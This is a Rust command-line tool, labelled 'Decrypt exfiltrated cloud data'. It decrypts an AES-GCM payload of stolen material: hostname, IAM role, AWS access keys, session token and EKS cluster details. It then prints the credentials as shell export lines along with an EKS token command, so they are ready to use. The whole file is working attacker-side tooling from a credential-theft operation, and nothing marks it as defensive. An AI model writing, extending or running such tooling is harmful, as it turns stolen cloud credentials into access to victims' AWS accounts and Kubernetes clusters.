use std::error::Error;
use std::fs;
use clap::Parser;
use serde::{Deserialize, Serialize};
use aes_gcm::{
    aead::{Aead, KeyInit},
    Aes256Gcm, Nonce
};
use sha2::{Sha256, Digest};
use base64::{Engine as _, engine::general_purpose};

#[derive(Parser, Debug)]
#[command(author, version, about = "Decrypt exfiltrated cloud data", long_about = None)]
struct Args {
    /// Input file containing encrypted JSON
    #[arg(short, long)]
    input: String,
    
    /// Password used for decryption
    #[arg(short, long)]
    password: String,
    
    /// Output file (optional, defaults to stdout)
    #[arg(short, long)]
    output: Option<String>,
}

#[derive(Debug, Deserialize)]
struct EncryptedPayload {
    nonce: String,
    ciphertext: String,
}

#[derive(Debug, Deserialize, Serialize)]
#[serde(rename_all = "PascalCase")]
struct AwsCredentials {
    access_key_id: String,
    secret_access_key: String,
    token: String,
    expiration: String,
    code: String,
    last_updated: String,
    #[serde(rename = "Type")]
    cred_type: String,
}

#[derive(Debug, Deserialize, Serialize)]
struct ExfilData {
    hostname: String,
    iam_info: String,
    role_name: String,
    credentials: AwsCredentials,
    cluster_name: Option<String>,
    api_server: Option<String>,
}

fn decrypt_data(encrypted: &EncryptedPayload, password: &str) -> Result<String, Box<dyn Error>> {
    // Derive the same 256-bit key from password using SHA-256
    let mut hasher = Sha256::new();
    hasher.update(password.as_bytes());
    let key_bytes = hasher.finalize();
    
    // Create cipher
    let cipher = Aes256Gcm::new_from_slice(&key_bytes)?;
    
    // Decode base64 nonce and ciphertext
    let nonce_bytes = general_purpose::STANDARD.decode(&encrypted.nonce)?;
    let ciphertext_bytes = general_purpose::STANDARD.decode(&encrypted.ciphertext)?;
    
    if nonce_bytes.len() != 12 {
        return Err(format!("Invalid nonce length: expected 12 bytes, got {}", nonce_bytes.len()).into());
    }
    
    let nonce = Nonce::from_slice(&nonce_bytes);
    
    // Decrypt
    let plaintext = cipher.decrypt(nonce, ciphertext_bytes.as_ref())
        .map_err(|e| format!("Decryption failed: {}. Wrong password?", e))?;
    
    Ok(String::from_utf8(plaintext)?)
}

fn main() {
    let args = Args::parse();
    
    // Read encrypted file
    let encrypted_content = match fs::read_to_string(&args.input) {
        Ok(content) => content,
        Err(e) => {
            eprintln!("Error reading file '{}': {}", args.input, e);
            std::process::exit(1);
        }
    };
    
    // Parse JSON
    let encrypted: EncryptedPayload = match serde_json::from_str(&encrypted_content) {
        Ok(data) => data,
        Err(e) => {
            eprintln!("Error parsing JSON: {}", e);
            std::process::exit(1);
        }
    };
    
    // Decrypt
    let decrypted = match decrypt_data(&encrypted, &args.password) {
        Ok(data) => data,
        Err(e) => {
            eprintln!("Error: {}", e);
            std::process::exit(1);
        }
    };
    
    // Parse the decrypted data as ExfilData to pretty print
    let exfil_data: ExfilData = match serde_json::from_str(&decrypted) {
        Ok(data) => data,
        Err(e) => {
            eprintln!("Warning: Could not parse decrypted data as ExfilData: {}", e);
            eprintln!("Raw decrypted content:");
            println!("{}", decrypted);
            std::process::exit(0);
        }
    };
    
    // Format output
    let output = serde_json::to_string_pretty(&exfil_data).unwrap();
    
    // Write to file or stdout
    match args.output {
        Some(output_file) => {
            if let Err(e) = fs::write(&output_file, &output) {
                eprintln!("Error writing to file '{}': {}", output_file, e);
                std::process::exit(1);
            }
            println!("Decrypted data written to: {}", output_file);
        }
        None => {
            println!("{}", output);
        }
    }
    
    // Display credentials in export format
    println!("\n=== AWS Credentials ===");
    println!("export AWS_ACCESS_KEY_ID={}", exfil_data.credentials.access_key_id);
    println!("export AWS_SECRET_ACCESS_KEY={}", exfil_data.credentials.secret_access_key);
    println!("export AWS_SESSION_TOKEN={}", exfil_data.credentials.token);
    
    if let Some(cluster_name) = exfil_data.cluster_name {
        println!("\n=== EKS Token ===");
        println!("aws eks get-token --cluster-name {}", cluster_name);
    }
}
